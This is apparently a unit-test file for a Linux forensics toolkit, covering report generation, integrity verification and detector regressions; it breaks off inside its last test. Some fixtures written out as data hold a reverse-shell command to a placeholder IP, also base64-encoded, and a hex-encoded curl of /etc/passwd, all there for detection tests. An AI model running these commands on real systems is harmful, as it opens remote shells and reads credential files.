#!/usr/bin/env python3
"""tests/unit/test_layout_v61.py — v6.1.0 CaseLayout contract tests.

Contains three layers of coverage:
  1. CaseLayout v6.1/legacy path-contract tests.
  2. A full end-to-end v6.1 post-collection pipeline test (apt indicators ->
     IOCs -> timeline -> Sigma -> findings index -> artifacts DB -> analyst
     annotations -> ATT&CK Navigator -> HTML report -> manifest -> delivery
     bundles -> independent run-integrity verification).
  3. Targeted v6.0/v6.1 regression tests (link validation, PDF escaping, secret
     filtering, symlink-safe walking, snapshot timestamps, obfuscated scripts,
     ClamAV invocation safety, default rules resolution).
"""
from __future__ import annotations

import base64
import contextlib
import gzip
import hashlib
import io
import json
import logging
import os
import re
import shlex
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

_HERE = Path(__file__).resolve().parent
_ROOT = _HERE.parent.parent
for _d in (_ROOT, _ROOT / "modules", _ROOT / "modules/core", _ROOT / "modules/analyzers",
           _ROOT / "modules/intel", _ROOT / "modules/reporting"):
    if str(_d) not in sys.path:
        sys.path.insert(0, str(_d))

from layout import CaseLayout  # noqa: E402

import apt_indicators  # noqa: E402
import attack_timeline  # noqa: E402
import extract_iocs  # noqa: E402
import sigma_export  # noqa: E402
import analyst_annotations  # noqa: E402
import build_delivery_bundle  # noqa: E402
import generate_attack_navigator_layer  # noqa: E402
import generate_findings_index  # noqa: E402
import generate_html_report  # noqa: E402
import populate_artifacts_db  # noqa: E402
import verify_run_integrity  # noqa: E402

from pdf_report import _html_document  # noqa: E402
from dfir_core import _SecretFilter, iter_evidence_files  # noqa: E402
from analyze_hidden_persistence import run as hidden_persistence_run  # noqa: E402
from verify_snapshot_timestamp import layer4_artifacts  # noqa: E402
from decode_obfuscated_scripts import analyze_file, decode_b64  # noqa: E402
from analyze_auditd import analyze as auditd_analyze  # noqa: E402
from audit_exposed_secrets import run as exposed_secrets_run  # noqa: E402
from dfir_deep_engine import browser_extract  # noqa: E402
import offline_sbom_cve  # noqa: E402
import elastic_behavior_matcher  # noqa: E402


def _run_module(mod, args):
    """Invoke a module's main() with stdout/stderr captured; return (rc, stdout)."""
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(io.StringIO()):
        rc = mod.main(list(args))
    return rc, buf.getvalue()


def _sha512(path: Path) -> str:
    h = hashlib.sha512()
    with path.open("rb") as fh:
        for chunk in iter(lambda: fh.read(1024 * 1024), b""):
            h.update(chunk)
    return h.hexdigest()


def _write_evidence_manifest(run_dir: Path) -> int:
    """Write run_dir/evidence_manifest.sha512 (delivery/ + manifest excluded)."""
    lines = []
    for p in sorted(run_dir.rglob("*")):
        if not p.is_file() or p.is_symlink():
            continue
        rel = p.relative_to(run_dir).as_posix()
        if rel.startswith("delivery/") or rel.startswith("evidence_manifest."):
            continue
        lines.append(f"{_sha512(p)}  ./{rel}\n")
    (run_dir / "evidence_manifest.sha512").write_text("".join(lines))
    return len(lines)


def _make_rfc3161_token(data_path: Path) -> bytes:
    """Create a genuine offline RFC 3161 time-stamp token with a self-signed TSA."""
    with tempfile.TemporaryDirectory() as td:
        d = Path(td)
        subprocess.run(
            ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-keyout", str(d / "tsa.key"),
             "-out", str(d / "tsa.crt"), "-days", "2", "-nodes", "-subj", "/CN=DFIR Test TSA",
             "-addext", "extendedKeyUsage=critical,timeStamping"],
            capture_output=True, check=True)
        (d / "tsa_serial").write_text("0100\n", encoding="utf-8")
        (d / "tsa.cnf").write_text(
            "[ tsa ]\n"
            "default_tsa = tsa_config1\n"
            "[ tsa_config1 ]\n"
            f"dir = {d}\n"
            f"serial = {d}/tsa_serial\n"
            "crypto_device = builtin\n"
            f"signer_cert = {d}/tsa.crt\n"
            f"certs = {d}/tsa.crt\n"
            f"signer_key = {d}/tsa.key\n"
            "signer_digest = sha256\n"
            "default_policy = 1.2.3.4.1\n"
            "other_policies = 1.2.3.4.5.6, 1.2.3.4.5.7\n"
            "digests = sha256, sha384, sha512\n"
            "accuracy = secs:1, millisecs:500, microsecs:100\n"
            "ordering = yes\n"
            "tsa_name = yes\n"
            "ess_cert_id_chain = no\n"
            "ess_cert_id_alg = sha256\n",
            encoding="utf-8")
        subprocess.run(
            ["openssl", "ts", "-query", "-data", str(data_path), "-sha512", "-cert",
             "-out", str(d / "query.tsq")],
            capture_output=True, check=True)
        subprocess.run(
            ["openssl", "ts", "-reply", "-queryfile", str(d / "query.tsq"),
             "-config", str(d / "tsa.cnf"), "-out", str(d / "token.tsr")],
            capture_output=True, check=True)
        return (d / "token.tsr").read_bytes()


class TestCaseLayout(unittest.TestCase):
    def test_v61_paths(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            run = Path(td) / "CASE-2026-001_20261204T000000Z"
            run.mkdir()
            L = CaseLayout(run)
            self.assertFalse(L.is_legacy)
            self.assertEqual(L.html_report, run / "DFIR_REPORT.html")
            self.assertEqual(L.manifest_file, run / "evidence_manifest.sha512")
            self.assertEqual(L.reports_dir, run / "reports")
            self.assertEqual(L.integrity_dir, run / "integrity")
            self.assertEqual(L.artifacts_dir, run / "artifacts")
            self.assertEqual(L.raw_dir, run / "raw")
            self.assertEqual(L.quarantine_dir, run / "quarantine")
            self.assertEqual(L.delivery_dir, run / "delivery")

    def test_legacy_detection(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            run = Path(td)
            audit = run / "forensic_audit_v4_20261204T000000Z"
            audit.mkdir()
            L = CaseLayout(audit)
            self.assertTrue(L.is_legacy)
            self.assertEqual(L.run_dir, run)
            self.assertEqual(L.audit_dir, audit)
            self.assertEqual(L.integrity_dir, audit / "01_integrity")

    def test_emit_sh(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            run = Path(td) / "CASE-2026-001_20261204T000000Z"
            run.mkdir()
            L = CaseLayout(run)
            out = L.emit_sh()
            self.assertIn("export DFIR_DIR_HTML=", out)
            self.assertIn(shlex.quote(str(run / "DFIR_REPORT.html")), out)
            # --emit-sh via CLI round-trips through the shell.
            proc = subprocess.run(
                ["python3", str(_ROOT / "modules/core/layout.py"), "--emit-sh", str(run)],
                capture_output=True, text=True)
            self.assertEqual(proc.returncode, 0)
            self.assertIn("export DFIR_DIR_REPORTS=", proc.stdout)


class TestV61FullE2EPipeline(unittest.TestCase):
    """Run the entire v6.1 post-collection chain against a realistic run dir."""

    def _requires_tools(self) -> None:
        for tool in ("openssl", "sha512sum", "sha256sum"):
            if shutil.which(tool) is None:
                self.skipTest(f"{tool} not available on PATH")

    def test_full_v61_pipeline(self) -> None:
        self._requires_tools()

        with tempfile.TemporaryDirectory() as td:
            run = Path(td) / "CASE-2026-001_20261204T000000Z"
            L = CaseLayout(run)
            L.ensure_dirs()

            # ------------------------------------------------------ artifacts
            (L.artifact_dir("antivirus") / "yara_builtin_hits.txt").write_text(
                "ReverseShell_Linux /bin/evil.sh\n"
                "0x4a:$p1: bash -i >& /dev/tcp/10.0.0.1/4444\n",
                encoding="utf-8")
            (L.artifact_dir("antivirus") / "01_clamav_full_scan.txt").write_text(
                "/bin/evil.bin: Win.Trojan.Agent-1234567 FOUND\n"
                "/bin/x.zip: Heuristics.Encrypted.Zip FOUND\n",
                encoding="utf-8")
            (L.artifact_dir("binaries_elf") / "unpackaged_elf.csv").write_text(
                "path,size\n", encoding="utf-8")
            (L.artifact_dir("filesystem") / "suspicious_files.json").write_text(
                json.dumps({"findings": [{"path": "/tmp/evil.sh",
                                          "mtime": "2026-12-03T10:00:00",
                                          "severity": "HIGH"}]}),
                encoding="utf-8")
            (L.artifact_dir("network") / "02_suspicious_logs").mkdir(parents=True, exist_ok=True)
            (L.artifact_dir("network") / "02_suspicious_logs" / "02_successful_logins.txt").write_text(
                "2026-12-03T10:00:00 login user=root from=8.8.8.8\n", encoding="utf-8")
            (L.artifact_dir("persistence") / "04_deep_reverse_shell_yara_hits.txt").write_text(
                "ReverseShell_YARA /bin/reverse.sh\n", encoding="utf-8")
            (L.artifact_dir("background_execution") / "rsyslog_logrotate_sabotage.txt").write_text(
                "rsyslog logrotate configuration replaced in /etc/logrotate.d/rsyslog\n",
                encoding="utf-8")

            # raw / quarantine / delivery anchors
            (L.raw_subdir("timelines") / "timeline.csv").write_text(
                "datetime,timestamp_desc\n2026-12-03T10:00:00,x\n", encoding="utf-8")
            (L.raw_subdir("carved") / "NOT_RUN.txt").write_text(
                "Deleted-file carving not run in this profile.\n", encoding="utf-8")
            (L.quarantine_dir / "artifact_triage_vault.zip").write_bytes(
                b"PK\x03\x04vault-encrypted-placeholder")

            # integrity / reports
            (L.integrity_dir / "CHAIN_OF_CUSTODY_VERIFICATION.txt").write_text(
                "Examiner: Test Examiner <test@example.com>\nVERIFICATION: PASS\n",
                encoding="utf-8")
            (L.integrity_dir / "case_metadata.json").write_text(
                json.dumps({"toolkit_version": "1.0.0", "git_commit": "abc123",
                            "case_id": "CASE-2026-001", "evidence_id": "disk.img",
                            "image_type": "ext4", "severity": "HIGH"}),
                encoding="utf-8")
            (L.integrity_dir / "MODULE_EXECUTION_AUDIT.csv").write_text(
                "module,check_name,status,detail\n01,integrity,OK,ok\n", encoding="utf-8")
            (L.integrity_dir / "snapshot_exclusions.json").write_text(
                json.dumps({"snapshot_tool": [], "exclusion_files": {}}), encoding="utf-8")
            (L.integrity_dir / "snapshot_timestamp_provenance.json").write_text(
                json.dumps({"layers": {"5_null_anachronism": {"anachronism_count": 0,
                                                              "rollback_count": 0}},
                            "terminus_post_quem_utc": None,
                            "terminus_ante_quem_utc": None}),
                encoding="utf-8")

            (L.reports_dir / "TRIAGE_SUMMARY.txt").write_text(
                "Case: CASE-2026-001 | Evidence: disk.img | Date (UTC): 2026-12-04T00:00:00Z "
                "| Image type: ext4 | Chain of custody: PASS\n"
                "Plaso timeline.csv rows: 1\n"
                "Recovered MS Teams messages: 5\n"
                "YARA (builtin) hits: 1\n"
                "ClamAV hits: 1\n",
                encoding="utf-8")
            (L.reports_dir / "FINAL_SUMMARY.txt").write_text(
                "Workflow completed successfully.\n", encoding="utf-8")
            (L.app_reports_dir / "ms-teams-test.pdf").write_bytes(b"%PDF-1.4 teams\n")

            # RFC 3161 token over the triage summary (a real parseable .tsr).
            (L.delivery_dir / "evidence_manifest.tsr").write_bytes(
                _make_rfc3161_token(L.reports_dir / "TRIAGE_SUMMARY.txt"))

            # ------------------------------------------------------ 1) APT --
            rc, _ = _run_module(apt_indicators, ["--audit-dir", str(run)])
            self.assertEqual(rc, 0)
            apt_json = L.artifact_dir("apt_indicators") / "apt_indicators.json"
            self.assertTrue(apt_json.is_file())
            apt = json.loads(apt_json.read_text(encoding="utf-8"))
            # YARA hit parsed from artifacts/antivirus/, and no self-reference.
            self.assertTrue(any(h.get("pattern") == "ReverseShell_Linux"
                                for h in apt.get("suspicious", [])))
            for h in apt.get("suspicious", []) + apt.get("confirmed", []):
                self.assertNotIn("apt_indicators", h.get("file", ""))

            # -------------------------------------------- 2) IOC/timeline/sigma
            for mod in (extract_iocs, attack_timeline, sigma_export):
                rc, _ = _run_module(mod, ["--audit-dir", str(run)])
                self.assertEqual(rc, 0)
            ap = L.artifact_dir("apt_indicators")
            for name in ("iocs.json", "misp_event.json", "IOCs.txt",
                         "attack_timeline.json", "attack_timeline.txt"):
                self.assertTrue((ap / name).is_file(), name)
            self.assertTrue(any((ap / "sigma_rules").glob("*.yml")))

            # ------------------------------------------------- 3) findings --
            rc, _ = _run_module(generate_findings_index,
                                ["--audit-dir", str(run), "--severity", "HIGH"])
            self.assertEqual(rc, 0)
            self.assertTrue((L.reports_dir / "FINDINGS_INDEX.txt").is_file())
            fi_path = L.artifact_dir("index") / "findings_index.json"
            self.assertTrue(fi_path.is_file())
            fi = json.loads(fi_path.read_text(encoding="utf-8"))
            findings = fi["findings"]
            self.assertTrue(findings)
            self.assertTrue(all(f["file"].startswith("artifacts/") for f in findings))
            scored = {f["file"] for f in findings if f["score"] > 0}
            self.assertIn("artifacts/persistence/04_deep_reverse_shell_yara_hits.txt", scored)
            self.assertIn("artifacts/background_execution/rsyslog_logrotate_sabotage.txt", scored)

            # ---------------------------------------------- 4) artifacts DB --
            rc, _ = _run_module(populate_artifacts_db, ["--audit-dir", str(run)])
            self.assertEqual(rc, 0)
            db_path = L.artifact_dir("index") / "case_artifacts.sqlite"
            self.assertTrue(db_path.is_file())
            self.assertFalse(Path(str(db_path) + "-wal").exists())
            self.assertFalse(Path(str(db_path) + "-shm").exists())
            conn = sqlite3.connect(str(db_path))
            try:
                module_ids = {r[0] for r in conn.execute(
                    "SELECT DISTINCT module_id FROM artifacts")}
            finally:
                conn.close()
            self.assertIn("antivirus", module_ids)
            self.assertIn("persistence", module_ids)
            self.assertNotIn("artifacts", module_ids)

            # ------------------------------------------- 5) annotations -----
            first_fid = findings[0]["finding_id"]
            ann_file = Path(td) / "analyst_annotations.json"
            ann_file.write_text(json.dumps([
                {"finding_id": first_fid, "disposition": "CONFIRMED_MALICIOUS",
                 "rationale": "confirmed by analyst", "reviewer": "tester"},
            ]), encoding="utf-8")
            rc, _ = _run_module(analyst_annotations,
                                ["--audit-dir", str(run), "--annotations", str(ann_file)])
            self.assertEqual(rc, 0)
            review = L.artifact_dir("index") / "analyst_review_summary.json"
            self.assertTrue(review.is_file())
            conn = sqlite3.connect(str(db_path))
            try:
                disp = conn.execute(
                    "SELECT disposition FROM artifacts WHERE finding_id=?",
                    (first_fid,)).fetchone()
            finally:
                conn.close()
            self.assertEqual(disp, ("CONFIRMED_MALICIOUS",))

            # ---------------------------------------------- 6) navigator ----
            rc, _ = _run_module(generate_attack_navigator_layer,
                                ["--audit-dir", str(run)])
            self.assertEqual(rc, 0)
            self.assertTrue((L.artifact_dir("index") / "attack_navigator_layer.json").is_file())

            # -------------------------------------------------- 7) HTML -----
            # Exercise the MITRE ATT&CK 2026 tactic names in the heatmap: T1070
            # (log sabotage) must still light the "Defense Evasion" column when
            # its tactic list uses the new "stealth"/"defense-impairment" names.
            real_mitre = generate_html_report._load_mitre

            def _mitre_2026():
                m = dict(real_mitre())
                if "T1070" in m:
                    t = dict(m["T1070"])
                    t["tactics"] = ["stealth", "defense-impairment"]
                    m["T1070"] = t
                return m

            generate_html_report._load_mitre = _mitre_2026
            try:
                rc, _ = _run_module(generate_html_report, [
                    "--audit-dir", str(run), "--examiner", "Test Examiner",
                    "--examiner-email", "test@example.com", "--domain", "testorg"])
            finally:
                generate_html_report._load_mitre = real_mitre
            self.assertEqual(rc, 0)
            html_path = run / "DFIR_REPORT.html"
            self.assertTrue(html_path.is_file())
            html_text = html_path.read_text(encoding="utf-8")

            # 0 broken links and 0 "../" links.
            self.assertEqual(generate_html_report._validate_links(html_text, run), [])
            hrefs = re.findall(r'href=["\']([^"\']+)["\']', html_text)
            self.assertTrue(hrefs)
            self.assertFalse(any(".." in h for h in hrefs))

            # MITRE 2026 stealth/defense-impairment heatmap lit (T1070 row has a
            # filled cell under Defense Evasion).
            self.assertEqual(generate_html_report._norm_tactic("stealth"), "Defense Evasion")
            self.assertEqual(generate_html_report._norm_tactic("defense-impairment"), "Defense Evasion")
            t1070_row = re.search(r"<tr><td class='mono tactic'>T1070</td>(.*?)</tr>",
                                  html_text, re.DOTALL)
            self.assertIsNotNone(t1070_row)
            self.assertIn("class='on'", t1070_row.group(1))

            # Teams PDF linked, carving NOT marked OK with NOT_RUN.txt present.
            self.assertIn("href='reports/app_pdfs/ms-teams-test.pdf'", html_text)
            self.assertIn("Deleted-file carving</td><td><span class=\"pill SKIP\">Not run</span>",
                          html_text)

            # ------------------------------------------------- 8) manifest ---
            n = _write_evidence_manifest(run)
            self.assertGreater(n, 0)
            self.assertTrue((run / "evidence_manifest.sha512").is_file())

            # ---------------------------------------------- 9) bundles ------
            rc, _ = _run_module(build_delivery_bundle, [
                "--run-dir", str(run), "--case-id", "CASE-2026-001",
                "--start-safe", "20261204T000000Z"])
            self.assertEqual(rc, 0)
            delivery = run / "delivery"
            self.assertTrue((delivery / "CASE-2026-001_20261204T000000Z_report_bundle.zip").is_file())
            self.assertTrue((delivery / "CASE-2026-001_20261204T000000Z_cert_forensic_package.zip").is_file())
            self.assertTrue((delivery / "CASE-2026-001_20261204T000000Z_report_bundle.zip.sha256").is_file())
            self.assertTrue((delivery / "CASE-2026-001_20261204T000000Z_cert_forensic_package.zip.sha256").is_file())

            import zipfile
            with zipfile.ZipFile(delivery / "CASE-2026-001_20261204T000000Z_report_bundle.zip") as zf:
                rb = zf.namelist()
            self.assertIn("DFIR_REPORT.html", rb)
            self.assertIn("delivery/evidence_manifest.tsr", rb)
            self.assertFalse(any(n.startswith("raw/") for n in rb))
            self.assertFalse(any(n.startswith("quarantine/") for n in rb))

            with zipfile.ZipFile(delivery / "CASE-2026-001_20261204T000000Z_cert_forensic_package.zip") as zf:
                cert = set(zf.namelist())
                readme = zf.read("CERT_HANDOFF_README.txt").decode("utf-8")
            self.assertIn("raw/timelines/timeline.csv", cert)
            self.assertIn("quarantine/artifact_triage_vault.zip", cert)
            self.assertIn("delivery/evidence_manifest.tsr", cert)
            self.assertIn("artifacts/apt_indicators/iocs.json", readme)
            self.assertIn("artifacts/index/attack_navigator_layer.json", readme)
            self.assertIn("artifacts/binaries_elf/sbom.cyclonedx.json", readme)
            self.assertIn("raw/timelines/", readme)

            # ---------------------------------------------- 10) verify ------
            rc, out = _run_module(verify_run_integrity, ["--run-dir", str(run)])
            self.assertEqual(rc, 0, out)
            self.assertIn("All integrity checks passed", out)
            self.assertEqual(out.count("manifest verified:"), 1)
            self.assertIn("RFC 3161 timestamp", out)


class TestTargetedRegressions(unittest.TestCase):
    def test_legacy_v60_elastic_teams_no_broken_links(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            run = Path(td)
            audit = run / "forensic_audit_v4_x"
            (audit / "01_integrity").mkdir(parents=True)
            (audit / "30_elastic_behavior").mkdir(parents=True)
            (audit / "11_ms_teams").mkdir(parents=True)
            (audit / "TRIAGE_SUMMARY.txt").write_text(
                "Case: LEGACY-1 | Evidence: disk.img | Date (UTC): 2026-12-04\n",
                encoding="utf-8")
            (audit / "FINAL_SUMMARY.txt").write_text("done\n", encoding="utf-8")
            (audit / "01_integrity/CHAIN_OF_CUSTODY_VERIFICATION.txt").write_text(
                "Examiner: X <x@example.com>\nVERIFICATION: PASS\n", encoding="utf-8")
            (audit / "01_integrity/MODULE_EXECUTION_AUDIT.csv").write_text(
                "module,check_name,status,detail\n30,elastic,OK,ok\n", encoding="utf-8")
            (audit / "01_integrity/snapshot_exclusions.json").write_text("{}", encoding="utf-8")
            (audit / "01_integrity/snapshot_timestamp_provenance.json").write_text(
                json.dumps({"layers": {}}), encoding="utf-8")
            (audit / "case_metadata.json").write_text(
                json.dumps({"toolkit_version": "1.0.0", "case_id": "LEGACY-1",
                            "image_type": "ext4"}), encoding="utf-8")
            (audit / "30_elastic_behavior/elastic_behavior_matches.json").write_text(
                json.dumps({"rules_evaluated": 1, "matches": []}), encoding="utf-8")
            (audit / "11_ms_teams/ms-teams-test.pdf").write_bytes(b"%PDF-1.4 teams\n")
            (audit / "findings_index.json").write_text(json.dumps({
                "overall_score": 80, "severity": "HIGH",
                "findings": [
                    {"finding_id": "F-001",
                     "file": "30_elastic_behavior/elastic_behavior_matches.json",
                     "category": "Elastic behavior", "severity": "HIGH", "score": 80,
                     "confirmed": False, "attack": ["T1059", "T1071"]},
                ],
            }), encoding="utf-8")

            report = generate_html_report.build(audit, "Examiner", "x@example.com")
            # Catches the double-prefix regression: legacy finding paths must be
            # prefixed exactly once (run_dir/forensic_audit_v4_x/<path>).
            self.assertEqual(generate_html_report._validate_links(report, audit), [])
            self.assertIn("ms-teams-test.pdf", report)
            self.assertIn("forensic_audit_v4_x/30_elastic_behavior/elastic_behavior_matches.json",
                          report)

    def test_pdf_html_document_escapes_quotes_and_backslash(self) -> None:
        doc = _html_document('Title "with" \\ quotes', '<p>ok</p>', "0" * 16)
        self.assertIn("<p>ok</p>", doc)
        self.assertIn("Title &quot;with&quot;", doc)
        self.assertIn("0" * 16, doc)

    def test_secret_filter_redacts_secret_in_args(self) -> None:
        f = _SecretFilter()
        secret = "SUPERSECRETVALUE123456"
        rec = logging.LogRecord("dfir_core", logging.INFO, __file__, 1,
                                "api_key=%s", (secret,), None)
        self.assertTrue(f.filter(rec))
        self.assertNotIn(secret, str(rec.msg))
        self.assertIn("REDACTED", str(rec.msg))
        self.assertIsNone(rec.args)

    def test_iter_evidence_files_ignores_outside_dir_symlink(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "root"
            base = root / "sub"
            base.mkdir(parents=True)
            outside = Path(td) / "outside"
            outside.mkdir()
            (outside / "secret.txt").write_text("secret", encoding="utf-8")
            (base / "inside.txt").write_text("ok", encoding="utf-8")
            (base / "escape").symlink_to(outside)  # directory symlink outside root

            yielded = list(iter_evidence_files(root, base))
            names = {p.name for p in yielded}
            self.assertIn("inside.txt", names)
            self.assertNotIn("secret.txt", names)
            self.assertNotIn("escape", names)

    def test_hidden_persistence_survives_broken_symlinks(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            nginx = root / "etc/nginx"
            nginx.mkdir(parents=True)
            (nginx / "broken.conf").symlink_to("/nonexistent/target.conf")
            sudoers_d = root / "etc/sudoers.d"
            sudoers_d.mkdir(parents=True)
            (sudoers_d / "broken").symlink_to("/nonexistent/sudoers-target")
            (root / "etc/sudoers").write_text("root ALL=(ALL) ALL\n", encoding="utf-8")

            data = hidden_persistence_run(root)
            self.assertIsInstance(data, dict)
            self.assertIn("sudoers_nopasswd", data)
            self.assertIn("nginx_proxy_pass", data)

    def test_default_rules_resolve_to_repo_rules(self) -> None:
        # Both modules must resolve their default rules/intel directory to the
        # repository's <repo>/rules (via parents[2]), never the module dir or cwd.
        self.assertEqual(offline_sbom_cve._TOOLKIT_ROOT, _ROOT)
        self.assertEqual(elastic_behavior_matcher._TOOLKIT_ROOT, _ROOT)
        self.assertTrue((_ROOT / "rules" / "intel" / "mitre_attack_compact.json").is_file())

        # Behavioral check from an unrelated CWD: the default must not depend on
        # where the module is invoked from.
        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "root"
            root.mkdir()
            out = Path(td) / "out"
            proc = subprocess.run(
                [sys.executable, str(_ROOT / "modules/analyzers/offline_sbom_cve.py"),
                 "--root", str(root), "--out", str(out)],
                cwd="/tmp", capture_output=True, text=True, timeout=120)
            self.assertEqual(proc.returncode, 0, proc.stderr)

            run_dir = Path(td) / "run"
            run_dir.mkdir()
            proc = subprocess.run(
                [sys.executable, str(_ROOT / "modules/intel/elastic_behavior_matcher.py"),
                 "--run-dir", str(run_dir)],
                cwd="/tmp", capture_output=True, text=True, timeout=120)
            self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_snapshot_timestamp_timesyncd_and_adjtime(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            clock = root / "var/lib/systemd/timesync/clock"
            clock.parent.mkdir(parents=True)
            clock.write_bytes(b"")
            os.utime(clock, (1700000000, 1700000000))
            adj = root / "etc/adjtime"
            adj.parent.mkdir(parents=True)
            adj.write_text("0.0 1700000000 0\nLOCAL\n", encoding="utf-8")

            l4 = layer4_artifacts(root)
            self.assertIn("timesyncd_clock_utc", l4)
            self.assertAlmostEqual(l4["timesyncd_clock_utc"], 1700000000.0, delta=5)
            self.assertEqual(l4["adjtime_utc"], 1700000000.0)

    def test_decode_obfuscated_base64_gzip_relative_path(self) -> None:
        payload = b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
        compressed = gzip.compress(payload)
        b64 = base64.b64encode(compressed).decode("ascii")
        decoded = decode_b64(b64)
        self.assertIn("/dev/tcp/10.0.0.1/4444", decoded)

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            script = root / "home/user/evil.sh"
            script.parent.mkdir(parents=True)
            script.write_text(f"echo {b64} | base64 -d\n", encoding="utf-8")
            hits = analyze_file(script, root)
            self.assertTrue(hits)
            self.assertEqual(hits[0]["file"], "home/user/evil.sh")
            self.assertFalse(hits[0]["file"].startswith("/"))

    def test_scan_antivirus_never_follows_symlinks_in_clamdscan(self) -> None:
        script = (_ROOT / "modules/scanners/scan_antivirus.sh").read_text(encoding="utf-8")
        # The --ping 30 readiness probe must be present.
        self.assertIn("clamdscan --ping 30", script)
        # No clamdscan invocation may pass a --follow-* symlink flag.
        for line in script.splitlines():
            if "clamdscan" in line:
                self.assertNotIn("--follow-file-symlinks", line)
                self.assertNotIn("--follow-dir-symlinks", line)
        # Persistent clamdscan --file-list= workers (no xargs clamdscan process
        # storm): every clamdscan invocation must use --file-list=, and no line
        # may mix xargs with clamdscan.
        self.assertIn("--file-list=", script)
        for line in script.splitlines():
            if "clamdscan" in line:
                self.assertNotIn("xargs", line)
        # Zero directory exclusions and zero ExcludePath lines: every directory
        # inside the mounted evidence root must be scanned.
        self.assertNotIn("-not -path", script)
        self.assertNotIn("ExcludePath", script)
        # Ephemeral tuned private clamd must be defined, and its EXIT trap must
        # chain mount_evidence.sh's _mnt_cleanup (never losing mount teardown).
        self.assertIn("_write_private_clamd_conf()", script)
        self.assertIn("_av_cleanup()", script)
        self.assertIn("declare -F _mnt_cleanup >/dev/null 2>&1 && _mnt_cleanup", script)
        # YARA --scan-list + --fast-scan (-f) in yara_scan(): one yara invocation
        # per layer (no broken `xargs ... yara` multi-target invocation).
        self.assertIn("--scan-list", script)
        self.assertIn("yara $yflags_arg -f --scan-list -N -s -w", script)
        self.assertNotIn("xargs -0 -r -n 200 yara", script)
        # Consolidated custom layer preferred, with the 4-layer fallback.
        self.assertIn("all_custom_layers.yarc", script)
        self.assertIn("=== LAYER: all_custom_layers ===", script)
        self.assertIn("for layer in linux_core scripts_webshells windows_pe_targeted yara_forge_core", script)
        # clamscan fallback must carry the full ClamAV 1.x tuning flags.
        self.assertIn("--max-scantime=60000", script)
        self.assertIn("--max-recursion=10", script)
        self.assertIn("--pcre-max-filesize=25M", script)
        self.assertIn("--alert-encrypted=no", script)
        # setup_rules.sh must build the consolidated all_custom_layers.yarc.
        setup_script = (_ROOT / "scripts/setup_rules.sh").read_text(encoding="utf-8")
        self.assertIn("all_custom_layers.yarc", setup_script)
        self.assertIn("ACCEPTED_CUSTOM_RULES", setup_script)
        # mount_evidence.sh must boost loop-device sequential read-ahead to 2 MiB.
        mount_script = (_ROOT / "modules/core/mount_evidence.sh").read_text(encoding="utf-8")
        self.assertIn("blockdev --setra 4096", mount_script)

    def test_mount_evidence_partition_glob_never_matches_host_loop(self) -> None:
        # R1: "${lo}"[0-9]* would match host devices /dev/loop10..19.
        script = (_ROOT / "modules/core/mount_evidence.sh").read_text(encoding="utf-8")
        self.assertNotIn('"${lo}"[0-9]*', script)

    def test_scan_antivirus_fdpass_probe_and_split_n_on_file(self) -> None:
        # R2 + E9: the clamdscan readiness probe must use --fdpass, and the
        # clamscan fallback must feed `split -n` a regular file (never a pipe).
        script = (_ROOT / "modules/scanners/scan_antivirus.sh").read_text(encoding="utf-8")
        self.assertIn("clamdscan --fdpass --no-summary", script)
        self.assertNotIn("| split -n", script)

    def test_yara_multi_file_cli_bug_not_reintroduced(self) -> None:
        # E1: classic YARA 4.x accepts ONE rules file per invocation; no yara
        # command line may pass the whole "${EXT_RULES[@]}" array at once.
        for name in ("main_audit.sh", "scan_hidden_access_and_shells.sh"):
            script = (_ROOT / "modules/scanners" / name).read_text(encoding="utf-8")
            for line in script.splitlines():
                if "yara" in line:
                    self.assertNotIn('"${EXT_RULES[@]}"', line, name)

    def test_auditd_symlinked_audit_dir_returns_empty(self) -> None:
        # E2: a symlinked audit dir must never read the analyst's host audit log.
        with tempfile.TemporaryDirectory() as td:
            outside = Path(td) / "outside"
            outside.mkdir()
            (outside / "audit.log").write_text(
                "type=SYSCALL msg=audit(1700000000.123:456): syscall=59\n"
                "type=EXECVE msg=audit(1700000000.123:456): a0=6375726c a1=2F6574632F706173737764\n",
                encoding="utf-8")
            link = Path(td) / "auditdir"
            link.symlink_to(outside)
            self.assertEqual(auditd_analyze(link), [])

    def test_verify_run_integrity_legacy_audit_dir_directly(self) -> None:
        # E3: --verify-run must accept a legacy forensic_audit_v4_* directory
        # directly without a ValueError on manifest.relative_to(run_dir).
        with tempfile.TemporaryDirectory() as td:
            run = Path(td)
            audit = run / "forensic_audit_v4_test"
            (audit / "01_integrity").mkdir(parents=True)
            (audit / "01_integrity" / "CHAIN_OF_CUSTODY_VERIFICATION.txt").write_text(
                "VERIFICATION: PASS\n", encoding="utf-8")
            lines = []
            for p in sorted(audit.rglob("*")):
                if not p.is_file() or p.is_symlink():
                    continue
                lines.append(f"{_sha512(p)}  ./{p.relative_to(run).as_posix()}\n")
            (run / "evidence_manifest.sha512").write_text("".join(lines))

            rc, out = _run_module(verify_run_integrity, ["--run-dir", str(audit)])
            self.assertEqual(rc, 0, out)

    def test_docker_config_secret_detected_and_masked(self) -> None:
        # E5: ~/.docker/config.json must be matched and its secret masked.
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            cfg = root / "home/u/.docker/config.json"
            cfg.parent.mkdir(parents=True)
            secret = "ABCDEFGHIJKLMNOP12345678"
            cfg.write_text(f'api_key={secret}\n', encoding="utf-8")
            data = exposed_secrets_run(root)
            self.assertTrue(data["findings"])
            self.assertTrue(any(f["type"] == "generic_api_key" for f in data["findings"]))
            self.assertNotIn(secret, json.dumps(data, ensure_ascii=False))

    def test_browser_extract_recovers_wal_only_rows(self) -> None:
        # E6: rows written only to places.sqlite-wal (not checkpointed) must be
        # recovered after removing &immutable=1 and replaying the copied -wal.
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
